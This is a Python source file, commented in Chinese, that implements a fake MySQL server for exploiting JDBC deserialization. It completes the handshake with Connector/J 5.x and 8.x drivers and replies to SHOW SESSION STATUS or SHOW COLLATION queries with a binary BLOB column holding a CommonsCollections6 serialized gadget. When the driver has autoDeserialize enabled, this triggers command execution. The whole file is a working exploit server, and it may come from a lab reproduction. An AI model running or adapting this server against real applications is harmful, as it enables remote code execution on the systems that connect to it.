#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
伪造的 MySQL 服务端 —— 纯 Python 标准库，零第三方依赖。

它不做任何真实数据库功能，只做三件事：
  1. 跟 JDBC 驱动完成 MySQL 握手，让驱动以为连上了 MySQL 5.0.2；
  2. 驱动发来内置查询时，按查询类型返回一张伪造的结果集；
  3. 结果集的某一列塞进 Java 序列化字节（CC6 gadget），驱动开着
     autoDeserialize 就会在 getObject() 里 readObject() 触发命令执行。

两条链子靠「查询类型 + 用户名」区分：
  yso8 + SHOW SESSION STATUS → payload8.bin（Connector/J 8.x）
  yso5 + SHOW COLLATION      → payload5.bin（Connector/J 5.1.x）

MySQL 报文格式：4 字节头（3 字节小端长度 + 1 字节序号）+ payload。
序号在读写两侧共享，每发/收一个包 +1；驱动每条命令前重置为 0。
"""

import asyncio
import struct
import sys

# 服务端声明的能力位。SECURE_CONNECTION / PLUGIN_AUTH 是驱动握手必需的，
# 少了会在连接阶段直接报错，根本走不到反序列化那一步。
CAPS = (
    0x00000001  # LONG_PASSWORD
    | 0x00000004  # LONG_FLAG
    | 0x00000008  # CONNECT_WITH_DB
    | 0x00000200  # PROTOCOL_41
    | 0x00002000  # TRANSACTIONS
    | 0x00008000  # SECURE_CONNECTION
    | 0x00080000  # PLUGIN_AUTH
)
STATUS_AUTOCOMMIT = 0x0002
CHARSET_UTF8 = 0x21
CHARSET_BINARY = 0x3F


def lenenc_int(n):
    """MySQL length-encoded integer：<251 一字节，否则 0xfc + 两字节。"""
    if n < 251:
        return bytes((n,))
    if n < 65536:
        return b"\xfc" + struct.pack("<H", n)
    return b"\xfd" + struct.pack("<I", n)[:3]


def lenenc_str(data):
    """length-encoded string = 长度前缀 + 原始字节（这里不做转义）。"""
    if data is None:
        return b"\xfb"
    if isinstance(data, str):
        data = data.encode("utf-8")
    return lenenc_int(len(data)) + data


def handshake_packet():
    """Initial Handshake Packet (Protocol 10)。"""
    return b"".join([
        b"\x0a",                       # protocol version 10
        b"5.0.2\x00",                  # server version：>4.1.0 才会走 SHOW COLLATION 链
        b"\x00" * 4,                   # connection id
        b"\x01" * 8,                   # auth-plugin-data part 1
        b"\x00",                       # filler
        struct.pack("<H", CAPS & 0xFFFF),
        bytes((CHARSET_UTF8,)),
        struct.pack("<H", STATUS_AUTOCOMMIT),
        struct.pack("<H", (CAPS >> 16) & 0xFFFF),
        b"\x00",                       # auth plugin data length
        b"\x00" * 10,                  # reserved
        b"\x00" * 13,                  # auth-plugin-data part 2
        b"mysql_clear_password\x00",   # 让驱动用明文插件，省掉 challenge 往返
    ])


def ok_packet():
    """OK：0x00 + affected_rows + last_insert_id + status + warnings。"""
    return b"\x00\x00\x00" + struct.pack("<HH", STATUS_AUTOCOMMIT, 0)


def eof_packet():
    """EOF：0xfe + warnings + status。"""
    return b"\xfe" + struct.pack("<HH", 0, STATUS_AUTOCOMMIT)


def column_packet(name):
    """
    Column Definition。

    关键点：type = 0xfc (MYSQL_TYPE_BLOB)、charset = 0x3f (binary)、
    flags = 0xffff（含 0x80 BINARY 位）。驱动判断「这是二进制字段且
    autoDeserialize=true 且开头是 AC ED」才会调 readObject()，这三项缺一不可。
    """
    return b"".join([
        lenenc_str("def"),
        lenenc_str(""),
        lenenc_str("a"),
        lenenc_str("a"),
        lenenc_str(name),
        lenenc_str(name),
        b"\x0c",
        struct.pack("<H", CHARSET_BINARY),
        struct.pack("<I", 0x1C),
        b"\xfc",                       # column type: BLOB
        b"\xff\xff",                   # flags：含 BINARY
        b"\x00",                       # decimals
        b"\x00\x00",                   # filler
    ])


class Conn:
    """把一个 asyncio stream 包装成「按 MySQL 报文收发」的连接。"""

    def __init__(self, reader, writer):
        self.reader = reader
        self.writer = writer
        self.seq = 0

    def reset(self):
        self.seq = 0

    async def recv(self):
        header = await self.reader.readexactly(4)
        length = header[0] | (header[1] << 8) | (header[2] << 16)
        self.seq = (header[3] + 1) & 0xFF
        return await self.reader.readexactly(length)

    def send(self, payload):
        n = len(payload)
        header = bytes((n & 0xFF, (n >> 8) & 0xFF, (n >> 16) & 0xFF, self.seq))
        self.seq = (self.seq + 1) & 0xFF
        self.writer.write(header + payload)

    async def flush(self):
        await self.writer.drain()

    def send_result(self, columns, rows):
        """发一张完整结果集：列数 → 列定义 → EOF → 若干行 → EOF。"""
        self.send(lenenc_int(len(columns)))
        for c in columns:
            self.send(column_packet(c))
        self.send(eof_packet())
        for row in rows:
            self.send(b"".join(lenenc_str(v) for v in row))
        self.send(eof_packet())


def parse_handshake_response(data):
    """从 HandshakeResponse41 里取客户端能力和用户名。"""
    client_caps = struct.unpack_from("<I", data, 0)[0]
    pos = 32  # 4 caps + 4 max_packet + 1 charset + 23 reserved
    end = data.index(b"\x00", pos)
    user = data[pos:end].decode("utf-8", "replace")
    return client_caps, user


async def handle(reader, writer):
    conn = Conn(reader, writer)
    peer = writer.get_extra_info("peername")
    print("[+] 新连接 from %s" % (peer,), flush=True)

    try:
        conn.send(handshake_packet())
        await conn.flush()

        data = await conn.recv()
        caps, user = parse_handshake_response(data)
        print("[+] 握手完成 user=%s client_caps=0x%x" % (user, caps), flush=True)
        conn.send(ok_packet())
        await conn.flush()

        while True:
            conn.reset()
            try:
                data = await conn.recv()
            except asyncio.IncompleteReadError:
                break
            if not data:
                break

            cmd = data[0]
            if cmd == 1:  # COM_QUIT
                break
            if cmd != 3:  # 只处理 COM_QUERY
                conn.send(ok_packet())
                await conn.flush()
                continue

            query = data[1:].decode("utf-8", "replace")
            low = query.lower().strip()
            print("    <= %s" % low[:120], flush=True)

            if "show variables" in low:
                # 驱动初始化时会读这些变量，给点合理值免得它报错退出
                conn.send_result(
                    ("Variable_name", "Value"),
                    [
                        ("max_allowed_packet", "67108864"),
                        ("system_time_zone", "UTC"),
                        ("time_zone", "SYSTEM"),
                        ("init_connect", ""),
                        ("auto_increment_increment", "1"),
                        ("transaction_isolation", "REPEATABLE-READ"),
                    ],
                )
            elif "show session status" in low:
                if user == "yso8":
                    print("    => 下发 payload8.bin (SHOW SESSION STATUS)", flush=True)
                    conn.send_result(("a", "b", "c"), [("11", PAYLOAD8, "2333")])
                else:
                    conn.send_result(("a", "b", "c"), [])
            elif "show collation" in low:
                if user == "yso5":
                    print("    => 下发 payload5.bin (SHOW COLLATION)", flush=True)
                    conn.send_result(("a", "b", "c"), [("11", PAYLOAD5, "2333")])
                else:
                    conn.send_result(("a", "b", "c"), [])
            elif "select 1" in low:
                conn.send_result(("database",), [("test",)])
            else:
                conn.send(ok_packet())

            await conn.flush()
    except (ConnectionResetError, BrokenPipeError):
        pass
    except Exception as e:
        print("[!] %s: %s" % (type(e).__name__, e), flush=True)
    finally:
        writer.close()
        try:
            await writer.wait_closed()
        except Exception:
            pass
        print("[-] 连接关闭 %s" % (peer,), flush=True)


def load_payload(path):
    try:
        with open(path, "rb") as f:
            return f.read()
    except OSError:
        print("[!] 缺少 %s，请先 docker compose build" % path, file=sys.stderr, flush=True)
        return b""


PAYLOAD8 = b""
PAYLOAD5 = b""

async def main():
    global PAYLOAD8, PAYLOAD5
    PAYLOAD8 = load_payload("/app/payload8.bin")
    PAYLOAD5 = load_payload("/app/payload5.bin")
    print("[*] payload8=%d bytes, payload5=%d bytes" % (len(PAYLOAD8), len(PAYLOAD5)), flush=True)
    print("[*] 伪造 MySQL 监听 0.0.0.0:3306", flush=True)
    server = await asyncio.start_server(handle, "0.0.0.0", 3306)
    async with server:
        await server.serve_forever()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
